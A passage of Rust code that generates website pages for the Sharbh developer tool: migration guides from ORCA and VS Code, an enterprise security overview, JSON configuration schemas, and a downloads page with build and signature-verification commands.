<tr><td>Workers &amp; Mailbox</td><td>Agent dispatch and message passing</td><td>Targeted workers (<code>--on &lt;server&gt; --inject &quot;&lt;prompt&gt;&quot;</code>) with active-run, DAG <code>pending</code>, open-gate, and single-active-dispatch per task enforcement, dispatch listing (<code>srx worker list --run &lt;id&gt; [--json]</code>, TUI <code>/worker-list</code>, <code>GET /api/v1/workers</code>), terminal settlement via <code>worker/done</code> (<code>completed</code>, <code>failed</code>, or <code>blocked</code>), fail-fast <code>400</code> validation across all Orca and worktree JSON POST routes (<code>16</code> in <code>srx-web</code>, <code>18</code> in <code>srx-relay</code>), Operator HTML Orca forms, and <code>srx</code> Orca CLI, bounded mailbox address, gate option, and task dependency caps, synchronous Q&amp;A (<code>srx inbox ask</code>), and selectors (<code>@all</code>, <code>@idle</code>, <code>@worktree:&lt;id&gt;</code>)</td></tr>\
<tr><td>Skills &amp; Config Import</td><td>Docs and executable YAML hooks</td><td>Built-in live binary skills (<code>srx skills get &lt;topic&gt;</code>) and passive <code>orca.yaml</code> preview/import (<code>srx import orca --write</code>, TUI <code>/import-orca</code>, web <code>/workspace/orca/preview</code>, <code>auto_run_denied = true</code>)</td></tr>\
<tr><td>Browser &amp; Preview</td><td>Embedded webview inside main shell</td><td><code>@eN</code> accessibility snapshots + OS handoff in <code>v0.1.0</code>; isolated <code>srx-webview</code> worker in <code>v0.2.0</code> (zero cookies)</td></tr>\
<tr><td>Mobile Companion</td><td>Hosted companion sync path</td><td>Unified <code>srx-mobile</code> core, single-use QR pairing, biometric Tier-3 approvals, <code>Orca Tasks</code>, <code>Orca Workers</code>, read-only TV <code>Orca Mailbox Reader</code> (<code>mark_read: false</code>), <code>Create CoW Worktree</code> / <code>Start Worker</code> / <code>Settle Worker</code> controls (omitted on TV kiosk), constrained worker outcome chips and Run ID sync, and <code>AirgapLocal</code> default</td></tr>\
<tr><td>Policy &amp; License</td><td>External runtime permissions</td><td>cvc5-verified Cedar fail-closed policy and clean-room <code>Apache-2.0</code> core (<code>ADR-0019</code>)</td></tr>\
</tbody></table></div>\n\
<h2>Quick Migration Checklist</h2>\n\
<ol class=\"prose\">\
<li>Start the loopback control plane: <code>srx up --yes --no-browser</code></li>\
<li>Create a copy-on-write worktree: <code>srx worktree create feat/demo --cow</code></li>\
<li>Start a targeted worker with an initial prompt: <code>srx worker start &lt;run&gt; &lt;task&gt; claude --on local --inject &quot;run tests&quot;</code></li>\
<li>Ask a worker and wait for a reply: <code>srx inbox ask &lt;run&gt; @idle &quot;status?&quot;</code></li>\
<li>Inspect built-in orchestration docs offline: <code>srx skills get orchestration</code></li>\
<li>Import an existing config passively (dry-run default): <code>srx import orca ./orca.yaml --write</code></li>\
<li>Open the origin-isolated web console: <code>srx web serve --bind 127.0.0.1:8443</code></li>\
<li>Pair mobile or tablet with explicit approval: <code>srx connect --qr</code> then <code>srx pair approve &lt;device_id&gt;</code></li>\
</ol>\n\
<p><a class=\"btn\" href=\"{}\">Surfaces {}</a> <a class=\"btn\" href=\"{}\">Workflows {}</a> <a class=\"btn\" href=\"{}\">Settings &amp; Config {}</a> <a class=\"btn\" href=\"{}\">Downloads {}</a></p>\n",
        resolver.href("/surfaces/"),
        icon("arrow-right"),
        resolver.href("/workflows/"),
        icon("arrow-right"),
        resolver.href("/config/"),
        icon("arrow-right"),
        resolver.href("/downloads/"),
        icon("arrow-right"),
    );
    insert(
        "/migrate/orca/",
        "ORCA Migration",
        "Side-by-side parity guide for moving ORCA worktree, terminal, browser, and mobile workflows to pure-Rust Sharbh.",
        &migrate_orca_body,
    );

    let migrate_vscode_body = format!(
        "<h1>Migrate from VS Code &amp; RSCode</h1>\n\
<p class=\"lead\">Bring familiar editor ergonomics, QuickAccess navigation, debugging, and task workflows into a pure-Rust workbench.</p>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Area</th><th>VS Code / Cursor / Zed</th><th>Sharbh Pure Rust (RSCode Parity)</th></tr></thead><tbody>\
<tr><td>Editor Core</td><td>Electron DOM or custom GPU buffer</td><td>Pure-Rust rope buffer (<code>srx-editor</code>), multi-cursor, CUA/Vim/Helix keymaps, and Zen Mode</td></tr>\
<tr><td>QuickAccess Palette</td><td><code>&gt;</code>, <code>@</code>, <code>:</code> modal launcher</td><td><code>&gt;</code> commands, <code>@</code> symbols, <code>:</code> line jump, plus <code>debug</code>, <code>ext</code>, <code>term</code>, and <code>view</code> filters</td></tr>\
<tr><td>IDE Subsystems</td><td>Integrated terminal, DAP, tests, notebooks, SCM</td><td>Bottom drawer tabs, DAP breakpoints, Test Explorer, Notebooks, preview switcher, and SCM graph</td></tr>\
<tr><td>Config &amp; Task Import</td><td><code>settings.json</code> and <code>tasks.json</code></td><td>Fail-closed JSONC importers; <code>folderOpen</code> auto-run is denied on untrusted repos</td></tr>\
<tr><td>Extensions &amp; Security</td><td>Unsandboxed JS extension host</td><td>Signed WASI 0.3 plugins, validated <code>UiSlotTree</code> slots, and <code>Apache-2.0</code> core</td></tr>\
</tbody></table></div>\n\
<h2>Quick Migration Checklist</h2>\n\
<ol class=\"prose\">\
<li>Verify local tooling and plugin health: <code>srx doctor</code></li>\
<li>Import workspace settings safely in restricted mode: <code>srx ide import-vscode</code></li>\
<li>Install signed WASI extensions from the verified catalog: <code>srx plugin install &lt;ref&gt;</code></li>\
<li>Resolve the native GPUI workbench surface: <code>srx surface --ui</code></li>\
</ol>\n\
<p><a class=\"btn\" href=\"{}\">Workflows {}</a> <a class=\"btn\" href=\"{}\">Settings &amp; Config {}</a> <a class=\"btn\" href=\"{}\">Enterprise Security {}</a> <a class=\"btn\" href=\"{}\">Downloads {}</a></p>\n",
        resolver.href("/workflows/"),
        icon("arrow-right"),
        resolver.href("/config/"),
        icon("arrow-right"),
        resolver.href("/enterprise/"),
        icon("arrow-right"),
        resolver.href("/downloads/"),
        icon("arrow-right"),
    );
    insert(
        "/migrate/vscode/",
        "VS Code & RSCode Migration",
        "Side-by-side parity guide for moving VS Code, Cursor, and Zed IDE workflows to pure-Rust Sharbh.",
        &migrate_vscode_body,
    );

    insert(
        "/ide/",
        "Native IDE & RSCode Parity",
        "Complete clean-room pure-Rust IDE parity with RSCode across views, workflows, UX, DX, settings, and six surfaces.",
        &render_ide_parity_body(resolver, SiteTarget::Website, &p),
    );

    insert(
        "/editor/",
        "Native Editor Parity",
        "Sublime-grade pure-Rust editor parity across desktop, SSH TUI, web, mobile, CLI, and TV kiosk.",
        &crate::pages::render_editor_page(resolver, is_pre_ga(data)),
    );

    insert(
        "/migrate/sublime/",
        "Migrate from Sublime Text",
        "Passive keymap, project, and macro migration from Sublime Text to pure-Rust Sharbh.",
        &crate::pages::render_migrate_sublime_page(resolver),
    );

    insert(
        "/outliner/",
        "Native Outliner & Logseq Parity",
        "Clean-room pure-Rust dual-grammar outliner, lazy SQLite graph index, and explicit vault workflows across six surfaces.",
        &crate::pages::render_outliner_page(resolver, is_pre_ga(data), SiteTarget::Website),
    );

    insert(
        "/migrate/logseq/",
        "Migrate from Logseq",
        "Passive pure-Rust EDN configuration import from Logseq to Sharbh with fail-closed script stripping.",
        &crate::pages::render_migrate_logseq_page(resolver),
    );

    let enterprise_body = format!(
        "<h1>Enterprise Security &amp; Governance</h1>\n\
<p class=\"lead\">Enforce fail-closed rules across every agent, tool, MCP server, and companion device.</p>\n\
<div class=\"grid grid-2\">\n\
<article class=\"card\"><h3>Managed Policy Hierarchy</h3><p>Evaluate tighten-only rules across <code>repo -&gt; user -&gt; org</code> with cvc5-verified Cedar policies.</p></article>\n\
<article class=\"card\"><h3>OS Confinement</h3><p>Isolate untrusted commands and WASI 0.3 plugins inside Landlock, namespaces, or microVMs.</p></article>\n\
<article class=\"card\"><h3>OS Keyring Secret Injection</h3><p>Block raw API keys in SQLite. Reference credentials strictly via <code>keychain://</code> pointers.</p></article>\n\
<article class=\"card\"><h3>Air-Gapped Local Weights</h3><p>Default to <code>AirgapLocal</code> egress with local <code>ollama</code>, <code>llama-cpp</code>, <code>mlx-lm</code>, <code>lm-studio</code>, and <code>vllm</code>.</p></article>\n\
<article class=\"card\"><h3>Tamper-Evident Audit Log</h3><p>Record actions, tool grants, and biometric approvals in hash-chained <code>srx-audit.db</code>.</p></article>\n\
<article class=\"card\"><h3>Zero Browser Storage</h3><p>The loopback and remote web UI stores zero cookies, <code>localStorage</code>, <code>IndexedDB</code>, or Service Workers.</p></article>\n\
</div>\n\
<p><a class=\"btn\" href=\"{}\">Downloads {}</a> <a class=\"btn\" href=\"{}\">Benchmarks {}</a></p>\n",
        resolver.href("/downloads/"),
        icon("arrow-right"),
        resolver.href("/benchmarks/"),
        icon("arrow-right"),
    );
    insert(
        "/enterprise/",
        "Enterprise Security",
        "Managed policy hierarchy, Cedar verification, OS confinement, OS keyring, and air-gapped defaults.",
        &enterprise_body,
    );

    static_files.insert(
        "schema/sharbh.json".to_owned(),
        "{\n  \"$schema\": \"https://json-schema.org/draft/2020-12/schema\",\n  \"title\": \"Sharbh Configuration\",\n  \"type\": \"object\",\n  \"properties\": {\n    \"theme\": { \"type\": \"string\" },\n    \"theme_slug\": { \"type\": \"string\", \"default\": \"sharbh-dark\", \"pattern\": \"^[a-z0-9_-]{1,64}$\" },\n    \"agent_mode\": { \"enum\": [\"Build\", \"Plan\", \"General\", \"Explore\"] },\n    \"default_agent_mode\": { \"enum\": [\"Build\", \"Plan\", \"General\", \"Explore\"], \"default\": \"Build\" },\n    \"delivery_mode\": { \"enum\": [\"steer\", \"queue\"] },\n    \"reasoning_effort\": { \"enum\": [\"low\", \"medium\", \"high\", \"max\"] },\n    \"compaction_buffer_pct\": { \"type\": \"integer\", \"minimum\": 5, \"maximum\": 50, \"default\": 20 },\n    \"diff_mode\": { \"enum\": [\"unified\", \"split\"], \"default\": \"unified\" },\n    \"show_thinking\": { \"type\": \"boolean\", \"default\": false },\n    \"keymap_mode\": { \"enum\": [\"cua\", \"vim\", \"helix\", \"sublime\", \"vscode\"], \"default\": \"cua\" },\n    \"two_phase_revert\": { \"type\": \"boolean\", \"default\": true },\n    \"voice_safety_gate\": { \"type\": \"boolean\", \"default\": true },\n    \"persisted_opencode_settings_sync\": { \"type\": \"boolean\", \"default\": true },\n    \"persistent_diff_comment_resolve\": { \"type\": \"boolean\", \"default\": true },\n    \"active_session_resume\": { \"type\": \"boolean\", \"default\": true },\n    \"session_titles_and_rename\": { \"type\": \"boolean\", \"default\": true },\n    \"session_unarchive\": { \"type\": \"boolean\", \"default\": true },\n    \"desktop_session_import\": { \"type\": \"boolean\", \"default\": true }\n  }\n}\n".to_owned(),
    );
    static_files.insert(
        "schema/cli.json".to_owned(),
        "{\n  \"$schema\": \"https://json-schema.org/draft/2020-12/schema\",\n  \"title\": \"Sharbh CLI Configuration\",\n  \"type\": \"object\",\n  \"properties\": {\n    \"keymap_mode\": { \"enum\": [\"cua\", \"vim\", \"helix\", \"sublime\", \"vscode\"] },\n    \"diff_mode\": { \"enum\": [\"unified\", \"split\"] },\n    \"show_thinking\": { \"type\": \"boolean\", \"default\": false },\n    \"default_agent_mode\": { \"enum\": [\"Build\", \"Plan\", \"General\", \"Explore\"] },\n    \"compaction_buffer_pct\": { \"type\": \"integer\", \"minimum\": 5, \"maximum\": 50, \"default\": 20 },\n    \"theme_slug\": { \"type\": \"string\", \"default\": \"sharbh-dark\" },\n    \"two_phase_revert\": { \"type\": \"boolean\", \"default\": true },\n    \"voice_safety_gate\": { \"type\": \"boolean\", \"default\": true },\n    \"cvd_safe\": { \"type\": \"boolean\", \"default\": false },\n    \"settings_set_flags\": { \"type\": \"array\", \"items\": { \"enum\": [\"--default-agent-mode\", \"--compaction-buffer-pct\", \"--theme-slug\", \"--diff-mode\", \"--show-thinking\", \"--keymap-mode\", \"--two-phase-revert\", \"--voice-safety-gate\"] } },\n    \"session_commands\": { \"type\": \"array\", \"items\": { \"enum\": [\"fork\", \"interrupt\", \"cancel-inbox\", \"move\", \"delete\", \"export\", \"import\", \"stats\", \"diff-comments\", \"diff-comments-resolve\", \"sessions_find\", \"resume\", \"sessions-rename\", \"sessions-unarchive\", \"sessions-mode\", \"pins\", \"voice\", \"import-opencode\"] } }\n  }\n}\n".to_owned(),
    );
    static_files.insert(
        "schema/ide.json".to_owned(),
        IDE_SETTINGS_SCHEMA_JSON.to_owned(),
    );
    static_files.insert(
        "schema/t3code.json".to_owned(),
        "{\n  \"$schema\": \"https://json-schema.org/draft/2020-12/schema\",\n  \"title\": \"Sharbh T3 Code Parity Settings\",\n  \"type\": \"object\",\n  \"properties\": {\n    \"default_thread_provider\": { \"type\": \"string\", \"default\": \"claude\" },\n    \"default_thread_env_mode\": { \"enum\": [\"worktree\", \"local\"], \"default\": \"worktree\" },\n    \"default_prompt_delivery\": { \"enum\": [\"steer\", \"queue\"], \"default\": \"steer\" },\n    \"auto_checkpoint_per_turn\": { \"type\": \"boolean\", \"default\": true },\n    \"default_pr_base_branch\": { \"type\": \"string\", \"default\": \"main\" },\n    \"control_plane_port\": { \"type\": \"integer\", \"minimum\": 1, \"maximum\": 65535, \"default\": 3773 },\n    \"control_plane_port_offset\": { \"type\": \"integer\", \"minimum\": 0, \"maximum\": 1000, \"default\": 0 },\n    \"t3_untrusted_hooks_blocked\": { \"type\": \"boolean\", \"default\": true },\n    \"require_approval_for_new_devices\": { \"type\": \"boolean\", \"default\": true },\n    \"show_byo_quota_telemetry\": { \"type\": \"boolean\", \"default\": true }\n  }\n}\n".to_owned(),
    );
    static_files.insert(
        "schema/t3.json".to_owned(),
        "{\n  \"$schema\": \"https://json-schema.org/draft/2020-12/schema\",\n  \"$id\": \"https://sharbh.dev/schema/t3.json\",\n  \"title\": \"Sharbh Fail-Closed t3.json Project Configuration\",\n  \"type\": \"object\",\n  \"properties\": {\n    \"$schema\": { \"type\": \"string\", \"maxLength\": 512 },\n    \"iconPath\": { \"type\": \"string\", \"maxLength\": 512 },\n    \"defaultThreadEnvMode\": { \"enum\": [\"local\", \"worktree\"], \"default\": \"worktree\" },\n    \"worktreeSubmodules\": { \"enum\": [\"recursive\", \"top-level\", \"none\"], \"default\": \"recursive\" },\n    \"worktreeSparsePatternsPath\": { \"type\": \"string\", \"maxLength\": 512 },\n    \"ignoreRepositories\": { \"type\": \"array\", \"maxItems\": 64, \"items\": { \"type\": \"string\", \"maxLength\": 512 }, \"default\": [] },\n    \"worktreeLayout\": {\n      \"type\": \"object\",\n      \"properties\": {\n        \"create\": { \"type\": \"string\", \"maxLength\": 4096 },\n        \"remove\": { \"type\": \"string\", \"maxLength\": 4096 }\n      }\n    },\n    \"scripts\": {\n      \"type\": \"array\",\n      \"maxItems\": 64,\n      \"items\": {\n        \"type\": \"object\",\n        \"required\": [\"name\", \"command\"],\n        \"properties\": {\n          \"name\": { \"type\": \"string\", \"minLength\": 1, \"maxLength\": 128 },\n          \"command\": { \"type\": \"string\", \"minLength\": 1, \"maxLength\": 4096 },\n          \"icon\": { \"type\": \"string\", \"maxLength\": 64 },\n          \"runOnWorktreeCreate\": { \"type\": \"boolean\", \"default\": false },\n          \"runOnSettle\": { \"type\": \"boolean\", \"default\": false },\n          \"stopOnSettle\": { \"type\": \"boolean\", \"default\": false },\n          \"async\": { \"type\": \"boolean\", \"default\": false },\n          \"previewUrl\": { \"type\": \"string\", \"maxLength\": 512 },\n          \"autoOpenPreview\": { \"type\": \"boolean\", \"default\": false }\n        }\n      }\n    }\n  }\n}\n".to_owned(),
    );
    static_files.insert(
        "schema/roam.json".to_owned(),
        "{\n  \"$schema\": \"https://json-schema.org/draft/2020-12/schema\",\n  \"title\": \"Sharbh Pi Roam Parity Settings and RPCs (ROAM_PARITY_V1)\",\n  \"type\": \"object\",\n  \"x-capability\": \"ROAM_PARITY_V1 (1 << 38)\",\n  \"x-opcodes\": [\"0x00D9\", \"0x00DA\", \"0x00DB\", \"0x00DC\", \"0x00DD\", \"0x00DE\", \"0x00DF\", \"0x00E0\", \"0x00E1\", \"0x00E2\", \"0x00E3\", \"0x00E4\", \"0x00E5\", \"0x00E6\", \"0x00E7\", \"0x00E8\", \"0x00E9\", \"0x00EA\", \"0x00EB\", \"0x00EC\", \"0x00ED\", \"0x00EE\"],\n  \"properties\": {\n    \"roam_start_app\": { \"enum\": [\"home\", \"coding\"], \"default\": \"home\" },\n    \"roam_chat_mode_default\": { \"enum\": [\"auto\", \"people\", \"agent\"], \"default\": \"auto\" },\n    \"roam_transcript_detail_level\": { \"type\": \"integer\", \"minimum\": 1, \"maximum\": 4, \"default\": 2 },\n    \"roam_text_zoom_pct\": { \"type\": \"integer\", \"minimum\": 75, \"maximum\": 175, \"default\": 100 },\n    \"roam_show_all_things\": { \"type\": \"boolean\", \"default\": false },\n    \"roam_place_inherit_default\": { \"type\": \"boolean\", \"default\": true },\n    \"roam_public_hosts\": { \"type\": \"array\", \"items\": { \"type\": \"string\" }, \"default\": [] },\n    \"roam_a2a_enabled\": { \"type\": \"boolean\", \"default\": false },\n    \"roam_canvas_follow_enabled\": { \"type\": \"boolean\", \"default\": true },\n    \"roam_widgets_sandbox_only\": { \"type\": \"boolean\", \"default\": true },\n    \"roam_backup_target\": { \"enum\": [\"disabled\", \"local_dir\", \"relay_encrypted\"], \"default\": \"disabled\" },\n    \"roam_onboarding_completed\": { \"type\": \"boolean\", \"default\": false }\n  }\n}\n".to_owned(),
    );
    static_files.insert(
        "schema/roam-plugin.json".to_owned(),
        "{\n  \"$schema\": \"https://json-schema.org/draft/2020-12/schema\",\n  \"$id\": \"https://sharbh.dev/schema/roam-plugin.json\",\n  \"title\": \"Sharbh Roam Plugin Manifest (roam.plugin)\",\n  \"type\": \"object\",\n  \"x-manifest-max-bytes\": 16384,\n  \"x-builtin-count\": 44,\n  \"x-required-count\": 6,\n  \"x-required-plugins\": [\"srx.auth\", \"srx.things\", \"srx.sessions\", \"srx.harness\", \"srx.control\", \"srx.chrome\"],\n  \"x-ui-extension-slots\": 12,\n  \"required\": [\"name\", \"title\", \"description\"],\n  \"properties\": {\n    \"$schema\": { \"type\": \"string\" },\n    \"name\": { \"type\": \"string\", \"minLength\": 1, \"maxLength\": 128 },\n    \"version\": { \"type\": \"string\", \"minLength\": 1, \"maxLength\": 256 },\n    \"title\": { \"type\": \"string\", \"minLength\": 1, \"maxLength\": 200 },\n    \"description\": { \"type\": \"string\", \"minLength\": 1, \"maxLength\": 600 },\n    \"icon\": { \"type\": \"string\", \"maxLength\": 256 },\n    \"requires\": { \"type\": \"array\", \"items\": { \"type\": \"string\", \"maxLength\": 128 } },\n    \"default\": { \"enum\": [\"on\", \"off\"], \"default\": \"on\" }\n  }\n}\n".to_owned(),
    );
    static_files.insert(
        "schema/antigravity-settings.json".to_owned(),
        "{\n  \"$schema\": \"https://json-schema.org/draft/2020-12/schema\",\n  \"title\": \"Sharbh Antigravity ADE Settings\",\n  \"type\": \"object\",\n  \"properties\": {\n    \"active_model\": { \"type\": \"string\", \"default\": \"local-default\" },\n    \"thinking_level\": { \"enum\": [\"low\", \"medium\", \"high\", \"xhigh\"], \"default\": \"high\" },\n    \"preset\": { \"enum\": [\"strict\", \"request_review\", \"proceed_in_sandbox\", \"auto\"], \"default\": \"request_review\" },\n    \"sandbox_enabled\": { \"type\": \"boolean\", \"default\": true },\n    \"non_workspace_file_access\": { \"enum\": [\"deny\", \"ask\", \"allow\"], \"default\": \"ask\" },\n    \"internet_access\": { \"enum\": [\"deny\", \"ask\", \"allow\"], \"default\": \"ask\" },\n    \"notifications_enabled\": { \"type\": \"boolean\", \"default\": true },\n    \"keep_awake\": { \"type\": \"boolean\", \"default\": false },\n    \"command_allowlist\": { \"type\": \"array\", \"items\": { \"type\": \"string\" } },\n    \"command_denylist\": { \"type\": \"array\", \"items\": { \"type\": \"string\" } },\n    \"browser_allowlist\": { \"type\": \"array\", \"items\": { \"type\": \"string\" } },\n    \"work_mode\": { \"enum\": [\"software_engineering\", \"knowledge_work\"], \"default\": \"software_engineering\" },\n    \"browser_tab_muted\": { \"type\": \"boolean\", \"default\": false }\n  }\n}\n".to_owned(),
    );
    static_files.insert(
        "schema/customizations.json".to_owned(),
        "{\n  \"$schema\": \"https://json-schema.org/draft/2020-12/schema\",\n  \"title\": \"Sharbh Customizations Manifest\",\n  \"type\": \"object\",\n  \"properties\": {\n    \"entries\": {\n      \"type\": \"array\",\n      \"items\": {\n        \"type\": \"object\",\n        \"properties\": {\n          \"name\": { \"type\": \"string\" },\n          \"path\": { \"type\": \"string\" },\n          \"trigger\": { \"enum\": [\"always_on\", \"model_decision\", \"glob\", \"manual\", \"on_demand\"] },\n          \"enabled\": { \"type\": \"boolean\", \"default\": true }\n        },\n        \"required\": [\"path\"]\n      }\n    }\n  }\n}\n".to_owned(),
    );
    static_files.insert(
        "schema/hooks.json".to_owned(),
        "{\n  \"$schema\": \"https://json-schema.org/draft/2020-12/schema\",\n  \"title\": \"Sharbh Lifecycle Hooks Configuration\",\n  \"type\": \"object\",\n  \"properties\": {\n    \"hooks\": {\n      \"type\": \"object\",\n      \"properties\": {\n        \"PreToolUse\": { \"type\": \"array\" },\n        \"PostToolUse\": { \"type\": \"array\" },\n        \"SessionStart\": { \"type\": \"array\" },\n        \"SessionEnd\": { \"type\": \"array\" },\n        \"Stop\": { \"type\": \"array\" },\n        \"UserPromptSubmit\": { \"type\": \"array\" },\n        \"PreCompact\": { \"type\": \"array\" }\n      }\n    }\n  }\n}\n".to_owned(),
    );
    static_files.insert(
        "schema/zed-settings.json".to_owned(),
        "{\n  \"$schema\": \"https://json-schema.org/draft/2020-12/schema\",\n  \"title\": \"Sharbh Zed Compatibility Settings\",\n  \"type\": \"object\",\n  \"properties\": {\n    \"theme\": { \"type\": \"string\" },\n    \"buffer_font_family\": { \"type\": \"string\" },\n    \"buffer_font_size\": { \"type\": \"number\", \"minimum\": 6, \"maximum\": 72 },\n    \"relative_line_numbers\": { \"enum\": [\"disabled\", \"enabled\", \"wrapped\"], \"default\": \"disabled\" },\n    \"tab_size\": { \"type\": \"integer\", \"minimum\": 1, \"maximum\": 16, \"default\": 4 },\n    \"soft_wrap\": { \"enum\": [\"none\", \"editor_width\", \"prefer_line\", \"bounded\"], \"default\": \"none\" },\n    \"vim_mode\": { \"type\": \"boolean\", \"default\": false },\n    \"edit_predictions_enabled\": { \"type\": \"boolean\", \"default\": true },\n    \"inline_blame_enabled\": { \"type\": \"boolean\", \"default\": true },\n    \"workspace_trust_required\": { \"type\": \"boolean\", \"default\": true },\n    \"strip_unsafe_keys\": { \"type\": \"boolean\", \"default\": true }\n  }\n}\n".to_owned(),
    );
    static_files.insert(
        "schema/delta-rpc.json".to_owned(),
        "{\n  \"$schema\": \"https://json-schema.org/draft/2020-12/schema\",\n  \"title\": \"Sharbh Delta & Multiplayer Threads RPC Contract (0x00B8..0x00BF, 0x00D0..0x00D4)\",\n  \"type\": \"object\",\n  \"properties\": {\n    \"opcodes\": {\n      \"type\": \"object\",\n      \"properties\": {\n        \"CMD_DELTA_SNAPSHOT\": { \"const\": \"0x00B8\" },\n        \"CMD_DELTA_RECORD_OP\": { \"const\": \"0x00B9\" },\n        \"CMD_DELTA_WORKTREE_FORK\": { \"const\": \"0x00BA\" },\n        \"CMD_DELTA_WORKTREE_SWITCH\": { \"const\": \"0x00BB\" },\n        \"CMD_DELTA_REWIND\": { \"const\": \"0x00BC\" },\n        \"CMD_DELTA_BLAME\": { \"const\": \"0x00BD\" },\n        \"CMD_DELTA_COMMENT\": { \"const\": \"0x00BE\" },\n        \"CMD_DELTA_SHARE\": { \"const\": \"0x00BF\" }\n      }\n    },\n    \"collab_opcodes\": {\n      \"type\": \"object\",\n      \"properties\": {\n        \"CMD_COLLAB_JOIN\": { \"const\": \"0x00D0\" },\n        \"CMD_COLLAB_LEAVE\": { \"const\": \"0x00D1\" },\n        \"CMD_COLLAB_FOLLOW\": { \"const\": \"0x00D2\" },\n        \"CMD_COLLAB_VOICE_STATE\": { \"const\": \"0x00D3\" },\n        \"CMD_COLLAB_PEER_CURSORS\": { \"const\": \"0x00D4\" }\n      }\n    },\n    \"collab_capability\": { \"const\": \"COLLAB_LIVE_V1 (1 << 31)\" },\n    \"deep_link_min_dwell_ms\": { \"const\": 500 },\n    \"persistence\": {\n      \"type\": \"object\",\n      \"properties\": {\n        \"file\": { \"const\": \"delta_state.json\" },\n        \"mode\": { \"const\": \"0600\" },\n        \"open_flags\": { \"const\": \"O_NOFOLLOW | O_NONBLOCK\" },\n        \"prompt_storage\": { \"const\": \"keyed BLAKE3 HMAC key only; zero raw prompts on disk\" }\n      }\n    },\n    \"share_uri_scheme\": { \"const\": \"srx://thread/<id>?relay=<url>\" },\n    \"refused_cloud_hosts\": {\n      \"const\": [\"delta.dev\", \"zed.dev\", \"zed.industries\"]\n    }\n  }\n}\n".to_owned(),
    );

    let tools_body = render_tool_explorer(
        data,
        resolver,
        "/tools",
        "/docs/guides/gtm/",
        "Tool Verdict Explorer",
        "Filter analyzed tools by verdict tier or sub-track with pure CSS.",
        dossier_link_mode,
    );
    let tools_meta_html = page_shell_with_meta(
        &ctx,
        "/tools/",
        "Tool Explorer",
        "Filter analyzed developer tools by verdict and sub-track.",
        &tools_body,
        ShellMeta {
            og_image: Some("og/tools.png"),
            ..ShellMeta::default()
        },
    );

    let matrix_doc = render_markdown_doc_with_assets(
        &data.matrix_md,
        &resolver.base_path,
        Some("features"),
        &route_map,
        &resolver.asset_versions,
    );
    insert(
        "/matrix/",
        "Cross-ADE Matrix",
        "Feature, token-saving, and auth-rotation comparison matrix.",
        &format!(
            "<article class=\"doc-article doc-article--wide\">{}</article>\n",
            matrix_doc.html
        ),
    );
    let roadmap_doc = render_markdown_doc_with_assets(
        &data.roadmap_md,
        &resolver.base_path,
        Some("design"),
        &route_map,
        &resolver.asset_versions,
    );
    insert(
        "/roadmap/",
        "Roadmap",
        &format!(
            "Sharbh {} crate release roadmap.",
            data.facts.roadmap.partition_label()
        ),
        &format!(
            "<article class=\"doc-article\">{}</article>\n",
            roadmap_doc.html
        ),
    );

    let downloads_body = match &data.release_manifest {
        None => {
            let stage_label = if data.facts.version.starts_with("0.0.") {
                "Pre-ADE Status"
            } else {
                "Pre-GA Status"
            };
            format!(
                "<h1>Downloads</h1>\n<div class=\"alert alert-warning\"><strong>{stage_label}:</strong> Current repository version is <code>v{}</code> ({} workspace crates). Signed multi-OS installers activate when a verified release manifest publishes.</div>\n\
<h2>Build From Source (All Surfaces)</h2>\n\
<div class=\"grid grid-2\">\n\
<article class=\"card\"><h3>CLI / TUI</h3><p class=\"muted\">Compile the local CLI, TUI, and daemon with stable Rust (no Node/npm toolchain):</p><pre><code>cargo build --release -p srx -p srxd</code></pre></article>\n\
<article class=\"card\"><h3>Desktop GUI</h3><p class=\"muted\">Build the native GPUI workbench with live session sync and 14-category settings:</p><pre><code>cargo build --release -p srx-ui --features gpui-native</code></pre></article>\n\
<article class=\"card\"><h3>Web Workbench</h3><p class=\"muted\">Serve the zero-JS SSR workspace with strict CSP over loopback or tunnel:</p><pre><code>srx web serve</code></pre></article>\n\
<article class=\"card\"><h3>iOS &amp; Android Mobile</h3><p class=\"muted\">Build the frozen 8-symbol C-ABI shells under <code>app/apple</code> and <code>app/android</code> and pair with <code>srx pair-qr</code>.</p></article>\n\
</div>\n\
<h2>Opt-In <code>ocpatch-v1</code> Delta Updates</h2>\n\
<p class=\"prose\">Auto-update is disabled by default. Verify an Ed25519-signed <code>ocpatch-v1</code> bundle explicitly with <code>srx upgrade --manifest &lt;path&gt;</code>.</p>\n\
<h2>Planned Signed Release Targets (<code>v0.1.0</code>)</h2>\n\
<div class=\"table-scroll\" tabindex=\"0\"><table><thead><tr><th>Platform</th><th>Target Triple</th><th>Format</th><th>Verification</th></tr></thead><tbody>\
<tr><td>macOS (Apple Silicon)</td><td><code>aarch64-apple-darwin</code></td><td><code>tar.gz</code> / DMG</td><td>SHA-256 + SSHSIG</td></tr>\
<tr><td>macOS (Intel)</td><td><code>x86_64-apple-darwin</code></td><td><code>tar.gz</code> / DMG</td><td>SHA-256 + SSHSIG</td></tr>\
<tr><td>Linux (x86_64)</td><td><code>x86_64-unknown-linux-gnu</code></td><td><code>tar.gz</code></td><td>SHA-256 + SSHSIG</td></tr>\
<tr><td>Linux (ARM64)</td><td><code>aarch64-unknown-linux-gnu</code></td><td><code>tar.gz</code></td><td>SHA-256 + SSHSIG</td></tr>\
<tr><td>Windows (x86_64)</td><td><code>x86_64-pc-windows-msvc</code></td><td><code>zip</code> / MSI</td><td>SHA-256 + SSHSIG</td></tr>\
</tbody></table></div>\n\
<h2>Verify Signatures</h2>\n\
<p class=\"prose\">Download <code>SHA256SUMS</code>, <code>SHA256SUMS.sig</code>, and <a href=\"https://github.com/Tantrh/sharbh/blob/main/.srx/allowed_signers\"><code>.srx/allowed_signers</code></a>, then run:</p>\n\
<div class=\"code-frame cli-card\"><div class=\"code-head\"><span class=\"code-lang\">shell</span><span class=\"cli-hint\">Click command to select</span></div>\
<pre><code><span class=\"cli-line\"><span class=\"cli-cmd\">sha256sum -c SHA256SUMS</span></span>\n\
<span class=\"cli-line\"><span class=\"cli-cmd\">ssh-keygen -Y verify -f .srx/allowed_signers -I sarvex@sharbh -n file -s SHA256SUMS.sig &lt; SHA256SUMS</span></span></code></pre></div>\n\
<p><a class=\"btn\" href=\"{}\">View Release Roadmap {}</a> <a class=\"btn\" href=\"{}\">Native Editor {}</a> <a class=\"btn\" href=\"{}\">Migrate from Sublime {}</a></p>\n",
                html_escape(&data.facts.version),
                data.workspace_crate_count,
                resolver.href("/roadmap/"),
                icon("arrow-right"),
                resolver.href("/editor/"),
                icon("arrow-right"),
                resolver.href("/migrate/sublime/"),
                icon("arrow-right")
            )
        }
